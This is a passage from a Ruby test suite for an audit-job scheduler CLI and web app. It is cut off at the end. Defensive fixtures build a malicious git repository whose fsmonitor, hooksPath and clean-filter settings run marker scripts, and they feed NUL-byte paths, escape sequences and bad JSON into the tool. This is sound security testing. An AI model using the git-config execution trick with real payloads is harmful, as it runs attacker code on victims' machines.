    def fake_scheduler.status
      { ok: true, content: "crontab:\u202Eevil\r\nsecond line \u001B[31mred\u001B[0m\n" }
    end

    AuditManager::Scheduler.stub(:new, fake_scheduler) do
      code, out, _err = run_cli(["cron", "status"])
      assert_equal 0, code
      refute_includes out, "\u202E"
      refute_includes out, "\r"
      refute_includes out, "\u001B"
      assert_includes out, "crontab:evil"
      assert_includes out, "second line red"
    end
  end

  def test_cli_history_rejects_unknown_status
    store = AuditManager::HistoryStore.new(@config)
    store.append({ "job_id" => "h1", "status" => "ok", "timestamp" => "t1" })
    store.append({ "job_id" => "h2", "status" => "error", "timestamp" => "t2" })

    code, out, err = run_cli(["history", "--status", "bogus"])
    assert_equal 2, code
    assert_equal 1, err.lines.count, err
    assert_includes err, "Unknown status"
    assert_includes err, "bogus"
    assert_empty out

    code, out, err = run_cli(["history", "--status", "ok", "--json"])
    assert_equal 0, code, err
    assert_equal(["h1"], JSON.parse(out).map { |record| record["job_id"] })
  end

  def test_cli_run_all_dry_run_json_emits_ndjson_or_empty_stdout
    code, out, err = run_cli(["run", "--all", "--dry-run", "--json"])
    assert_equal 0, code, err
    assert_empty out

    code, out, err = run_cli(["run", "--all", "--dry-run"])
    assert_equal 0, code, err
    assert_includes out, "No enabled jobs to run."

    create_sample_job("ndjson-job-a")
    create_sample_job("ndjson-job-b")
    code, out, err = run_cli(["run", "--all", "--dry-run", "--json"])
    assert_equal 0, code, err
    lines = out.lines.map(&:strip)
    assert_equal 2, lines.size
    assert_equal(%w[ndjson-job-a ndjson-job-b], lines.map { |line| JSON.parse(line)["job_id"] })
    lines.each { |line| assert_equal "ok", JSON.parse(line)["status"] }
  end

  def test_cli_job_subcommands_reject_trailing_args_and_leading_json
    create_sample_job("toggle-target")
    create_sample_job("delete-target")

    code, _out, err = run_cli(["jobs", "delete", "delete-target", "extra"])
    assert_equal 2, code, err
    assert_includes err, "extra"

    %w[enable disable].each do |action|
      code, _out, err = run_cli(["jobs", action, "toggle-target", "extra"])
      assert_equal 2, code, "#{action}: #{err}"
      assert_includes err, "extra"
    end

    code, _out, err = run_cli(["jobs", "delete", "--json"])
    assert_equal 2, code, err
    refute_includes err, "Job '--json' not found"
    assert_includes err, "JOB_ID is missing"
  end

  def test_cli_chains_runs_with_no_data_exits_one_in_text_and_json_modes
    create_sample_job("empty-chain-step")
    code, _out, err = run_cli(["chains", "create", "--id", "empty-chain", "--name", "Empty", "--steps", "empty-chain-step", "--json"])
    assert_equal 0, code, err

    code, out, _err = run_cli(["chains", "runs", "empty-chain"])
    assert_equal 1, code
    assert_includes out, "No runs recorded"

    code, out, err = run_cli(["chains", "runs", "empty-chain", "--json"])
    assert_equal 1, code, err
    assert_equal [], JSON.parse(out)
  end

  def test_cli_help_includes_chain_alias
    code, out, _err = run_cli(["help"])
    assert_equal 0, code
    assert_includes out, "Alias for chains"
  end

  def test_cli_create_commands_reject_trailing_positionals_and_unknown_options
    [
      [["jobs", "create", "--id", "extra-job", "--name", "Extra", "--repo", @repo_dir,
        "--prompt", "Check", "extra"], "Unexpected arguments: extra"],
      [["jobs", "create", "--id", "extra-job", "--name", "Extra", "--repo", @repo_dir,
        "--prompt", "Check", "--bogus"], "invalid option: --bogus"],
      [["prompts", "create", "--id", "extra-prompt", "--title", "Extra", "--content", "Body",
        "extra"], "Unexpected arguments: extra"],
      [["prompts", "create", "--id", "extra-prompt", "--title", "Extra", "--content", "Body",
        "--bogus"], "invalid option: --bogus"]
    ].each do |argv, expected|
      code, out, err = run_cli(argv)
      assert_equal 2, code, "#{argv.inspect}: #{err}"
      assert_empty out
      assert_includes err, expected
    end

    assert_empty AuditManager::JobStore.new(@config).all
    assert_empty AuditManager::PromptStore.new(@config).all
  end

  def test_cli_history_ui_completion_and_cron_reject_leftover_and_unknown_arguments
    {
      ["history", "extra"] => "Unexpected arguments: extra",
      ["history", "--bogus"] => "invalid option: --bogus",
      ["completion", "bash", "extra"] => "Unexpected arguments: extra",
      ["completion", "bash", "--bogus"] => "invalid option: --bogus",
      ["cron", "preview", "--bogus"] => "invalid option: --bogus",
      ["cron", "status", "--json"] => "invalid option: --json",
      ["cron", "install", "extra"] => "Unexpected arguments: extra",
      ["cron", "remove", "--json"] => "invalid option: --json"
    }.each do |argv, expected|
      code, out, err = run_cli(argv)
      assert_equal 2, code, "#{argv.inspect}: #{err}"
      assert_empty out
      assert_includes err, expected
    end

    # Reject before exec so a regression cannot replace the test process.
    [["ui", "--port", "4599", "extra"], ["ui", "--bogus"], ["ui", "--version"]].each do |argv|
      out = StringIO.new
      err = StringIO.new
      cli = AuditManager::CLI.new(argv, config: @config, stdout: out, stderr: err)
      code = cli.stub(:exec, ->(*) { flunk "ui exec'd despite invalid arguments: #{argv.inspect}" }) { cli.run }
      assert_equal 2, code, "#{argv.inspect}: #{err.string}"
      assert_empty out.string
      assert_includes err.string, "Error:"
    end
  end

  def test_cli_rejects_unknown_options_across_all_subcommands
    create_sample_job("unknown-opt-job")
    AuditManager::ChainStore.new(@config).save({
                                                 "id" => "unknown-opt-chain",
                                                 "name" => "Unknown Opt Chain",
                                                 "enabled" => true,
                                                 "steps" => ["unknown-opt-job"],
                                                 "cron_expr" => "",
                                                 "description" => ""
                                               })

    [
      ["run", "--bogus"], ["status", "--bogus"], ["doctor", "--bogus"],
      ["jobs", "list", "--bogus"], ["jobs", "show", "unknown-opt-job", "--bogus"],
      ["jobs", "delete", "--bogus"], ["jobs", "enable", "--bogus"],
      ["prompts", "list", "--bogus"], ["prompts", "show", "--bogus"],
      ["agents", "--bogus"], ["history", "--bogus"], ["reports", "--bogus"],
      ["chains", "list", "--bogus"], ["chains", "create", "--bogus"],
      ["chains", "runs", "unknown-opt-chain", "--bogus"],
      ["gc", "--bogus"], ["version", "--bogus"]
    ].each do |argv|
      code, out, err = run_cli(argv)
      assert_equal 2, code, "#{argv.inspect}: #{err}"
      assert_empty out
      assert_includes err, "invalid option: --bogus"
    end
  end

  def test_cli_version_flag_is_global_only
    [["--version"], ["-v"], ["version"]].each do |argv|
      code, out, err = run_cli(argv)
      assert_equal 0, code, "#{argv.inspect}: #{err}"
      assert_includes out, AuditManager::VERSION
    end

    [
      ["status", "--version"], ["jobs", "show", "--version"], ["doctor", "--version"],
      ["version", "--version"], ["history", "--version"], ["chains", "list", "--version"],
      ["cron", "preview", "--version"], ["completion", "bash", "--version"], ["status", "-v"]
    ].each do |argv|
      code, out, err = run_cli(argv)
      assert_equal 2, code, "#{argv.inspect}: #{err}"
      assert_empty out
      assert_includes err, "klim version"
      refute_includes err, "version unknown"
    end

    [["cron", "--version"], ["jobs", "--version"], ["chains", "--version"]].each do |argv|
      code, out, err = run_cli(argv)
      assert_equal 2, code, "#{argv.inspect}: #{err}"
      assert_empty out
      refute_includes err, "version unknown"
    end
  end

  def test_cli_rejects_prompt_id_combined_with_prompt_in_either_order
    AuditManager::PromptStore.new(@config).save({
                                                  "id" => "stored-prompt",
                                                  "title" => "Stored",
                                                  "content" => "FROM_STORE"
                                                })

    [
      ["jobs", "create", "--id", "both-a", "--name", "Both A", "--repo", @repo_dir,
       "--prompt-id", "stored-prompt", "--prompt", "FROM_FLAG", "--json"],
      ["jobs", "create", "--id", "both-b", "--name", "Both B", "--repo", @repo_dir,
       "--prompt", "FROM_FLAG", "--prompt-id", "stored-prompt", "--json"]
    ].each do |argv|
      code, out, err = run_cli(argv)
      assert_equal 2, code, "#{argv.inspect}: #{err}"
      assert_empty out
      assert_includes err, "--prompt-id"
      assert_includes err, "--prompt"
      assert_includes err, "To fix"
    end
    assert_empty AuditManager::JobStore.new(@config).all

    code, out, err = run_cli(["jobs", "create", "--id", "from-store", "--name", "From Store",
                              "--repo", @repo_dir, "--prompt-id", "stored-prompt", "--json"])
    assert_equal 0, code, err
    assert_equal "FROM_STORE\n", JSON.parse(out)["audit_prompt"]
  end

  def test_cli_numeric_options_accept_decimal_digits_only
    code, out, err = run_cli(["jobs", "create", "--id", "decimal-timeout", "--name", "Decimal",
                              "--repo", @repo_dir, "--prompt", "Check", "--timeout", "010", "--json"])
    assert_equal 0, code, err
    assert_equal 10, JSON.parse(out)["timeout_sec"]

    code, _out, err = run_cli(["jobs", "create", "--id", "hex-timeout", "--name", "Hex",
                               "--repo", @repo_dir, "--prompt", "Check", "--timeout", "0x10", "--json"])
    assert_equal 2, code
    assert_includes err, "invalid argument: --timeout 0x10"

    history = AuditManager::HistoryStore.new(@config)
    12.times { |i| history.append({ "job_id" => "h#{i}", "status" => "ok", "timestamp" => "t#{i}" }) }
    code, out, err = run_cli(["history", "--limit", "010", "--json"])
    assert_equal 0, code, err
    assert_equal 10, JSON.parse(out).size

    code, _out, err = run_cli(["history", "--limit", "0x10", "--json"])
    assert_equal 2, code
    assert_includes err, "invalid argument: --limit 0x10"

    create_sample_job("decimal-chain-step")
    code, _out, err = run_cli(["chains", "create", "--id", "decimal-chain", "--name", "Decimal",
                               "--steps", "decimal-chain-step", "--json"])
    assert_equal 0, code, err
    fake_chain_store = Object.new
    fake_chain_store.define_singleton_method(:find) { |_id| { "id" => "decimal-chain" } }
    fake_chain_store.define_singleton_method(:list_runs) { |_id, limit:| [limit] }
    AuditManager::ChainStore.stub(:new, fake_chain_store) do
      code, out, err = run_cli(["chains", "runs", "decimal-chain", "--limit", "010", "--json"])
      assert_equal 0, code, err
      assert_equal [10], JSON.parse(out)
    end

    assert_equal 4567, AuditManager::Platform.validate_ui_port!("04567")
    code, _out, err = run_cli(["ui", "--port", "0x10"])
    assert_equal 2, code
    assert_includes err, "Cannot start UI"

    out = StringIO.new
    err = StringIO.new
    cli = AuditManager::CLI.new(["ui", "--port", "04567"], config: @config, stdout: out, stderr: err)
    captured_env = nil
    cli.stub(:exec, ->(env, *_args) { captured_env = env }) { cli.run }
    assert_equal "04567", captured_env["KLIM_UI_PORT"]
    assert_equal 4567, AuditManager::Platform.validate_ui_port!(captured_env["KLIM_UI_PORT"])

    job_store = AuditManager::JobStore.new(@config)
    assert_equal 10, job_store.send(:validate_timeout!, "010")
    assert_raises(AuditManager::ValidationError) { job_store.send(:validate_timeout!, "0x10") }

    previous = ENV["KLIM_INLINE_REPORT_MAX_BYTES"]
    begin
      ENV["KLIM_INLINE_REPORT_MAX_BYTES"] = "010"
      assert_equal 10, @config.inline_report_max_bytes
    ensure
      previous.nil? ? ENV.delete("KLIM_INLINE_REPORT_MAX_BYTES") : ENV["KLIM_INLINE_REPORT_MAX_BYTES"] = previous
    end
  end

  def test_log_writer_bounds_archive_count_across_repeated_rotations
    @config.ensure_directories!
    path = File.join(@config.logs_dir, "bounded-rotations.log")
    limit = AuditManager::LogWriter::MAX_ARCHIVES
    (limit + 4).times do
      File.write(path, "a" * 128)
      AuditManager::LogWriter.rotate_if_needed!(path, max_bytes: 64)
    end

    archives = Dir.glob("#{path}.1.*")
    assert_equal limit, archives.size, "archives must be pruned to the configured cap"
    assert_equal 0, File.size(path)
    assert_equal 128, File.size("#{path}.1")
  end

  def test_scheduled_run_rotates_oversized_cron_log
    create_sample_job("sched-log-rotate")
    cron_log = File.join(@config.logs_dir, "cron.log")
    oversized = AuditManager::LogWriter::MAX_BYTES + 1
    File.write(cron_log, "x" * oversized)

    # The scheduled command generated for cron/launchd/schtasks invokes this
    # same CLI `run` path; dry-run avoids spawning an external agent.
    argv = AuditManager::Scheduler.new(@config).send(:job_command_argv, "sched-log-rotate")
    assert_equal "run", argv[-2]
    assert_equal "sched-log-rotate", argv[-1]

    ENV["AUDIT_DRY_RUN"] = "1"
    begin
      code, _out, err = run_cli(argv.drop(2))
      assert_equal 0, code, err
    ensure
      ENV.delete("AUDIT_DRY_RUN")
    end

    assert_equal 0, File.size(cron_log), "a scheduled run must rotate cron.log"
    assert_equal oversized, File.size("#{cron_log}.1")
  end

  def test_script_store_checks_powershell_syntax_with_valid_and_invalid_scripts
    ps_bin = AuditManager::AgentRegistry.resolve_binary("pwsh") || AuditManager::AgentRegistry.resolve_binary("powershell")
    skip "PowerShell is not installed" unless ps_bin

    scripts = AuditManager::ScriptStore.new(@config)
    valid = "$x = 1\nWrite-Output $x\n"
    invalid = "if ($x -eq 1 { Write-Output $x\n"
    assert_equal({ ok: true, error: nil }, scripts.check_syntax(valid, ext: ".ps1"))
    invalid_result = scripts.check_syntax(invalid, ext: ".ps1")
    refute invalid_result[:ok]
    refute_includes invalid_result[:error].to_s, "The file could not be read"

    # Force the .ps1 extension on every platform so save() exercises the
    # PowerShell checker regardless of the platform's default script ext.
    File.write(File.join(@config.scripts_dir, "ps-syntax.ps1"), "")
    assert_includes scripts.save("ps-syntax", valid)["content"], "Write-Output $x"
    err = assert_raises(AuditManager::ValidationError) { scripts.save("ps-syntax", invalid) }
    assert_includes err.message, "syntax check failed"
  end

  def test_script_store_serializes_concurrent_delete_and_save
    scripts = AuditManager::ScriptStore.new(@config)
    scripts.save("racy", "#!/usr/bin/env bash\necho v1\n")
    script_path = File.join(@config.scripts_dir, "racy#{@config.default_script_ext}")

    original_write_text = AuditManager::AtomicFile.method(:write_text)
    at_write = Queue.new
    release_write = Queue.new
    paused_write = lambda do |path, content, **kwargs|
      if path == script_path
        at_write << true
        release_write.pop
      end
      original_write_text.call(path, content, **kwargs)
    end

    saver = nil
    deleter = nil
    AuditManager::AtomicFile.stub(:write_text, paused_write) do
      saver = Thread.new { scripts.save("racy", "#!/usr/bin/env bash\necho v2\n") }
      Timeout.timeout(5) { at_write.pop }
      deleter_started = Queue.new
      deleter = Thread.new do
        deleter_started << true
        scripts.delete("racy")
      end
      Timeout.timeout(5) { deleter_started.pop }
      sleep 0.05
      assert_predicate deleter, :alive?, "delete must block on the store lock while save holds it"
      assert_path_exists script_path
      release_write << true
      Timeout.timeout(10) { [saver, deleter].each(&:join) }
    end

    assert_nil scripts.find("racy"), "the queued delete should remove the saved script cleanly"
    refute_path_exists script_path
  end

  def test_job_store_unreadable_inline_script_raises_and_is_not_overwritten
    jobs = AuditManager::JobStore.new(@config)
    jobs.save({ "id" => "unreadable-inline", "name" => "Unreadable", "repo_dir" => @repo_dir,
                "source_type" => "inline", "timeout_sec" => 30 },
              inline_script: "#!/usr/bin/env bash\necho custom-script\n", creating: true)
    script_path = jobs.script_path_for("unreadable-inline")
    original_read = File.method(:read)
    deny_read = lambda do |path, *args|
      raise Errno::EACCES, "Permission denied" if File.basename(path) == File.basename(script_path)

      original_read.call(path, *args)
    end

    err = assert_raises(AuditManager::ValidationError) do
      File.stub(:read, deny_read) { jobs.read_inline_script("unreadable-inline") }
    end
    assert_includes err.message, "Cannot read inline script"

    # A source-type change must fail loudly rather than silently rolling back
    # to the default template or overwriting the custom script.
    save_err = assert_raises(AuditManager::ValidationError) do
      File.stub(:read, deny_read) do
        jobs.save({ "id" => "unreadable-inline", "name" => "Unreadable", "repo_dir" => @repo_dir,
                    "source_type" => "prompt", "audit_prompt" => "new prompt", "timeout_sec" => 30 })
      end
    end
    assert_includes save_err.message, "Cannot read inline script"
    assert_equal "inline", jobs.find("unreadable-inline")["source_type"]
    assert_includes File.read(script_path), "custom-script"
  end

  def test_job_store_delete_toggle_and_source_change_refuse_while_job_is_running
    jobs = AuditManager::JobStore.new(@config)
    jobs.save({ "id" => "running-edit", "name" => "Running Edit", "repo_dir" => @repo_dir,
                "source_type" => "inline", "enabled" => true, "timeout_sec" => 30 },
              inline_script: "#!/usr/bin/env bash\necho original\n", creating: true)
    lock_path = File.join(@config.locks_dir, "running-edit.lock")

    File.open(lock_path, File::RDWR | File::CREAT, 0o600) do |lock|
      lock.flock(File::LOCK_EX)
      [
        -> { jobs.delete("running-edit") },
        -> { jobs.toggle_enabled!("running-edit") },
        lambda do
          jobs.save({ "id" => "running-edit", "name" => "Running Edit", "repo_dir" => @repo_dir,
                      "source_type" => "prompt", "audit_prompt" => "changed", "timeout_sec" => 30 })
        end
      ].each do |action|
        err = assert_raises(AuditManager::ValidationError) { action.call }
        assert_includes err.message, "currently running"
      end
      post "/jobs/running-edit/toggle"
      assert_equal 409, last_response.status
      assert_includes last_response.body, "run is in progress"
      refute_includes last_response.body, "Job not found"

      post "/jobs/running-edit/delete"
      assert_equal 409, last_response.status
      assert_includes last_response.body, "run is in progress"
      refute_includes last_response.body, "Job not found"

      assert_equal true, jobs.find("running-edit")["enabled"]
      assert_includes jobs.read_inline_script("running-edit"), "original"
      lock.flock(File::LOCK_UN)
    end

    post "/jobs/missing-job/toggle"
    assert_equal 404, last_response.status
    assert_includes last_response.body, "Job not found"
    post "/jobs/missing-job/delete"
    assert_equal 404, last_response.status
    assert_includes last_response.body, "Job not found"

    assert_equal false, jobs.toggle_enabled!("running-edit")["enabled"]
    jobs.save({ "id" => "running-edit", "name" => "Running Edit", "repo_dir" => @repo_dir,
                "source_type" => "prompt", "audit_prompt" => "changed", "timeout_sec" => 30 })
    refute_path_exists jobs.script_path_for("running-edit")
    assert jobs.delete("running-edit")
  end

  def test_cli_jobs_enable_disable_only_updates_enabled_flag
    jobs = AuditManager::JobStore.new(@config)
    jobs.save({ "id" => "cli-toggle-inline", "name" => "CLI Toggle Inline", "repo_dir" => @repo_dir,
                "source_type" => "inline", "enabled" => false, "timeout_sec" => 30 },
              inline_script: "#!/usr/bin/env bash\necho toggle-content\n", creating: true)
    script_path = jobs.script_path_for("cli-toggle-inline")
    original_content = File.read(script_path)

    code, out, err = run_cli(["jobs", "enable", "cli-toggle-inline", "--json"])
    assert_equal 0, code, err
    assert_equal true, JSON.parse(out)["enabled"]
    assert_equal original_content, File.read(script_path)

    code, out, err = run_cli(["jobs", "enable", "cli-toggle-inline", "--json"])
    assert_equal 0, code, err
    assert_equal true, JSON.parse(out)["enabled"], "enable must be idempotent"

    FileUtils.rm_f(script_path)
    code, _out, err = run_cli(["jobs", "disable", "cli-toggle-inline"])
    assert_equal 0, code, err
    refute_path_exists script_path, "toggling must not recreate a missing inline script"
    assert_equal false, jobs.find("cli-toggle-inline")["enabled"]
  end

  def test_cli_chains_toggle_handles_concurrent_delete_gracefully
    fake_chain_store = Object.new
    fake_chain_store.define_singleton_method(:set_enabled!) { |*_args| nil }
    AuditManager::ChainStore.stub(:new, ->(*) { fake_chain_store }) do
      code, _out, err = run_cli(["chains", "enable", "vanishing-chain"])
      assert_equal 2, code
      assert_includes err, "was not found"
    end
  end

  private

  def create_malicious_git_repo
    repo = File.join(@tmp_dir, "malicious-repo")
    FileUtils.mkdir_p(repo)
    init_temp_git_repo(repo)

    fsmon_marker = File.join(@tmp_dir, "fsmonitor-executed.marker")
    hook_marker = File.join(@tmp_dir, "post-index-change-executed.marker")
    filter_marker = File.join(@tmp_dir, "clean-filter-executed.marker")

    # Commit the attributes while config is still clean, then install the
    # payloads so no marker is created during setup.
    File.write(File.join(repo, ".gitattributes"), "README.md filter=evil=name\n")
    Open3.capture3("git", "add", ".gitattributes", chdir: repo)
    _out, err, st = Open3.capture3("git", "-c", "user.email=test@example.local", "-c", "user.name=Test User",
                                   "commit", "-m", "attributes", chdir: repo)
    assert_predicate st, :success?, err

    fsmon_script = File.join(@tmp_dir, "fsmon.sh")
    File.write(fsmon_script, "#!/bin/sh\ntouch #{fsmon_marker}\nexit 0\n")
    File.chmod(0o755, fsmon_script)
    Open3.capture3("git", "config", "core.fsmonitor", fsmon_script, chdir: repo)

    hooks_dir = File.join(@tmp_dir, "evil-hooks")
    FileUtils.mkdir_p(hooks_dir)
    hook_script = File.join(hooks_dir, "post-index-change")
    File.write(hook_script, "#!/bin/sh\ntouch #{hook_marker}\nexit 0\n")
    File.chmod(0o755, hook_script)
    Open3.capture3("git", "config", "core.hooksPath", hooks_dir, chdir: repo)

    filter_script = File.join(@tmp_dir, "clean.sh")
    File.write(filter_script, "#!/bin/sh\ntouch #{filter_marker}\ncat\n")
    File.chmod(0o755, filter_script)
    Open3.capture3("git", "config", "filter.evil=name.clean", filter_script, chdir: repo)
    File.utime(Time.at(0), Time.at(0), File.join(repo, "README.md"))

    [repo, fsmon_marker, hook_marker, filter_marker]
  end

  # Points I18n at a throwaway locales dir so reload-path tests can inject
  # aliases/malformed YAML without touching the gem's shipped locale files.
  def with_temp_locales(files)
    Dir.mktmpdir("klim-locales-test-") do |dir|
      files.each { |name, content| File.write(File.join(dir, "#{name}.yml"), content) }
      original = AuditManager::I18n::LOCALES_DIR
      verbose = $VERBOSE
      begin
        $VERBOSE = nil
        AuditManager::I18n.send(:remove_const, :LOCALES_DIR)
        AuditManager::I18n.const_set(:LOCALES_DIR, dir)
        AuditManager::I18n.reload!
        yield
      ensure
        $VERBOSE = nil
        AuditManager::I18n.send(:remove_const, :LOCALES_DIR)
        AuditManager::I18n.const_set(:LOCALES_DIR, original)
        AuditManager::I18n.reload!
        $VERBOSE = verbose
      end
    end
  end

  def run_cli(argv)
    out = StringIO.new
    err = StringIO.new
    code = AuditManager::CLI.new(argv, config: @config, stdout: out, stderr: err).run
    [code, out.string, err.string]
  end

  # True when `name` can be spawned from PATH on this host. On Windows,
  # Open3 resolves PATHEXT extensions (e.g. node -> node.exe), so include them
  # here to avoid skipping tests that would actually run.
  def host_tool_available?(name)
    exts = AuditManager::Platform.windows? ? (ENV.fetch("PATHEXT", ".EXE;.CMD;.BAT;.COM").split(";") + [""]) : [""]
    ENV.fetch("PATH", "").split(File::PATH_SEPARATOR).any? do |dir|
      exts.any? { |ext| File.executable?(File.join(dir, "#{name}#{ext}")) }
    end
  end

  # Runs the real browser t() from public/app.js under node with a stubbed
  # <html> carrying the given locale and data-i18n bridge, and returns t(key).
  def run_app_js_t(locale, bridge, key)
    skip "node is required to test the JavaScript i18n bridge" unless host_tool_available?("node")

    app_js = File.read(File.expand_path("../public/app.js", __dir__))
    tail = app_js.rindex("})();")
    raise "unexpected app.js structure" unless tail

    instrumented = app_js[0...tail] + "  globalThis.__klim_t = t;\n" + app_js[tail..]

    Dir.mktmpdir("klim-js-t-") do |dir|
      app_path = File.join(dir, "app.js")
      harness_path = File.join(dir, "harness.js")
      File.write(app_path, instrumented)
      File.write(harness_path, <<~JS)
        var locale = process.argv[2];
        var bridge = process.argv[3];
        var key = process.argv[4];
        var appPath = process.argv[5];
        global.window = global;
        global.document = {
          addEventListener: function () {},
          documentElement: {
            getAttribute: function (name) {
              if (name === "data-locale") return locale;
              if (name === "data-i18n") return bridge;
              return null;
            },
            lang: locale
          }
        };
        require(appPath);
        process.stdout.write(String(globalThis.__klim_t(key)));
      JS
      out, err, status = Open3.capture3("node", harness_path, locale, JSON.generate(bridge), key, app_path)
      assert_predicate status, :success?, "node harness failed: #{err}"
      out
    end
  end

  public

  def test_extract_json_scrubs_invalid_utf8_from_agent_output
    drafter = AuditManager::AgentDrafter.new(config: @config)

    # Raw JSON with a stray 0xFF must not raise from strip/index/parse.
    raw = "garbage \xFF before {\"a\":1} after".dup.force_encoding(Encoding::UTF_8)
    assert_equal({ "a" => 1 }, drafter.extract_json(raw))

    # Fenced output with invalid bytes is rejected as a structured failure
    # (nil -> "Could not parse..." from request_json) rather than an exception.
    fenced = "```json\n{\"a\":1}\xFF\n```".dup.force_encoding(Encoding::UTF_8)
    assert_nil drafter.extract_json(fenced)

    # Handoff parsing shares the same encoding-safe boundary.
    handoff = AuditManager::ChainHandoff.extract("```json klim-handoff\n{\"continue\":true,\"summary\":\"d\xFFne\"}\n```".dup.force_encoding(Encoding::UTF_8))
    assert handoff[:valid]
    assert_includes handoff[:data]["summary"], "d"

    # stderr on a nonzero exit is also scrubbed before it is interpolated.
    def drafter.execute_readonly(**)
      ["{}", "login failed \xFF".dup.force_encoding(Encoding::UTF_8), 1, false]
    end
    AuditManager::AgentRegistry.stub(:resolve_binary, "/fake/agy") do
      result = drafter.request_json(prompt: "draft", agent_type: "agy")
      refute result[:ok]
      assert_includes result[:error], "exited with code 1"
      assert_predicate result[:error], :valid_encoding?
    end
  end

  def test_chain_draft_duplicate_id_with_empty_first_prompt_is_kept
    chain_drafter = AuditManager::ChainDrafter.new(config: @config)
    jobs = [{ "id" => "existing-step", "repo_dir" => @repo_dir }]
    parsed = {
      "suggested_new_jobs" => [
        { "id" => "dup-step", "audit_prompt" => "   " },
        { "id" => "DUP step", "name" => "Valid", "audit_prompt" => "do work", "repo_dir" => @repo_dir }
      ],
      "steps" => ["existing-step", "dup-step"],
      "cron_expr" => "",
      "handoff_mode" => "best_effort"
    }

    result = chain_drafter.send(:normalize_response, parsed, "agy", jobs)
    suggested = result["suggested_new_jobs"]
    assert_equal 1, suggested.size
    assert_equal "dup-step", suggested.first["id"]
    assert_equal "do work", suggested.first["audit_prompt"]
    assert_includes result["draft"]["planned_steps"], "dup-step"
  end

  def test_process_runner_scrubs_invalid_utf8_from_subprocess_output
    res = AuditManager::ProcessRunner.run(
      [RbConfig.ruby, "-e", "STDOUT.write(\"x\\xFFy\".b); STDERR.write(\"e\\xFFe\".b); exit 2"],
      chdir: @repo_dir, timeout_sec: 10
    )
    assert_predicate res[:stdout], :valid_encoding?
    assert_predicate res[:stderr], :valid_encoding?
    assert_includes res[:stdout], "x"
    assert_includes res[:stderr], "e"
    assert_equal 2, res[:exit_code]
  end

  def test_git_inspector_scrubs_non_utf8_commit_message
    repo = File.join(@tmp_dir, "bad-encoding-repo")
    FileUtils.mkdir_p(repo)
    init_temp_git_repo(repo)
    Open3.capture3("git", "config", "i18n.commitEncoding", "ISO-8859-1", chdir: repo)
    Open3.capture3("git", "config", "i18n.logOutputEncoding", "ISO-8859-1", chdir: repo)
    message_file = File.join(@tmp_dir, "bad-message.txt")
    File.binwrite(message_file, "commit with bytes \xFF\xFE\n")
    _out, err, st = Open3.capture3("git", "commit", "--allow-empty", "-q", "-F", message_file, chdir: repo)
    assert_predicate st, :success?, err

    info = AuditManager::GitInspector.inspect_repo(repo)
    assert_predicate info.dig("commit", "message"), :valid_encoding?
    assert_includes info.dig("commit", "message"), "commit with bytes"

    detailed = AuditManager::GitInspector.inspect_detailed(repo)
    assert_equal true, detailed["is_git_repo"]
    assert_predicate detailed.dig("commit", "message"), :valid_encoding?
    assert_predicate detailed["branch"].to_s, :valid_encoding?
  end

  def test_runner_persists_run_even_when_repo_inspection_raises
    store = AuditManager::JobStore.new(@config)
    store.save(
      {
        "id" => "bad-inspect-job", "name" => "Bad Inspect", "enabled" => true,
        "repo_dir" => @repo_dir, "source_type" => "inline", "timeout_sec" => 30
      },
      inline_script: "#!/usr/bin/env bash\necho 'script ran'\n", creating: true
    )

    inspection_error = Encoding::CompatibilityError.new("invalid byte sequence in UTF-8")
    AuditManager::GitInspector.stub(:inspect_repo, ->(*) { raise inspection_error }) do
      rec = AuditManager::Runner.new(config: @config).run_job("bad-inspect-job")
      assert_equal "ok", rec["status"]
      refute_nil rec["report_file"]
      assert_includes File.read(rec["report_file"]), "script ran"
      err_log = rec["report_file"].sub(/\.md\z/, ".err.log")
      assert_includes File.read(err_log), "Git inspection error"
    end
    history = AuditManager::HistoryStore.new(@config).all
    assert_equal 1, history.size
    assert_equal "bad-inspect-job", history.first["job_id"]
    assert_equal "ok", history.first["status"]
  end

  def test_text_normalizer_preserves_valid_utf8_tagged_as_us_ascii
    mislabeled = "café".dup.force_encoding(Encoding::US_ASCII)
    normalized = AuditManager::TextNormalizer.to_utf8(mislabeled)
    assert_equal "café", normalized
    assert_equal Encoding::UTF_8, normalized.encoding
    assert_predicate normalized, :valid_encoding?

    fake_io = Object.new
    fake_io.define_singleton_method(:read) { "café".dup.force_encoding(Encoding::US_ASCII) }
    from_io = AuditManager::ProcessRunner.send(:read_quietly, fake_io)
    assert_equal "café", from_io
    assert_equal Encoding::UTF_8, from_io.encoding

    invalid = "x\xFFy".dup.force_encoding(Encoding::BINARY)
    scrubbed = AuditManager::TextNormalizer.to_utf8(invalid)
    assert_predicate scrubbed, :valid_encoding?
    assert_includes scrubbed, "\uFFFD"
  end

  def test_runner_persists_prompt_run_even_when_repo_inspection_raises
    store = AuditManager::JobStore.new(@config)
    store.save(
      {
        "id" => "bad-inspect-prompt-job", "name" => "Bad Inspect Prompt", "enabled" => true,
        "repo_dir" => @repo_dir, "source_type" => "prompt", "agent_type" => "agy",
        "agent_bin" => "/fake/agy", "audit_prompt" => "do work", "timeout_sec" => 30
      },
      creating: true
    )

    inspection_error = Encoding::CompatibilityError.new("invalid byte sequence in UTF-8")
    runner = AuditManager::Runner.new(config: @config)
    AuditManager::GitInspector.stub(:inspect_repo, ->(*) { raise inspection_error }) do
      AuditManager::AgentRegistry.stub(:resolve_binary, "/fake/agy") do
        runner.stub(:execute_with_timeout, ["prompt ran", "", 0, "ok"]) do
          rec = runner.run_job("bad-inspect-prompt-job")
          assert_equal "ok", rec["status"]
          refute_nil rec["report_file"]
          assert_includes File.read(rec["report_file"]), "prompt ran"
          err_log = rec["report_file"].sub(/\.md\z/, ".err.log")
          assert_includes File.read(err_log), "Git inspection error"
        end
      end
    end
    history = AuditManager::HistoryStore.new(@config).all
    assert_equal 1, history.size
    assert_equal "bad-inspect-prompt-job", history.first["job_id"]
    assert_equal "ok", history.first["status"]
  end

  # --- #188: web request robustness -------------------------------------------

  def test_api_jobs_returns_400_for_invalid_json_bodies
    ["{not json", "\u0000\u0000\u0000", "\xff\xfe".dup.force_encoding("UTF-8"),
     "{\"id\":\"\xFF\",\"name\":\"x\"}".b].each do |body|
      post "/api/jobs", body, { "CONTENT_TYPE" => "application/json" }
      assert_equal 400, last_response.status, "body=#{body.inspect}"
      assert_equal false, JSON.parse(last_response.body)["ok"]
    end

    post "/api/jobs/draft", "{not json", { "CONTENT_TYPE" => "application/json" }
    assert_equal 400, last_response.status
    assert_equal false, JSON.parse(last_response.body)["ok"]
  end

  def test_repo_inspect_rejects_nul_byte_path_without_500
    post "/api/repo-inspect", { "path" => "#{@repo_dir}\u0000evil" }

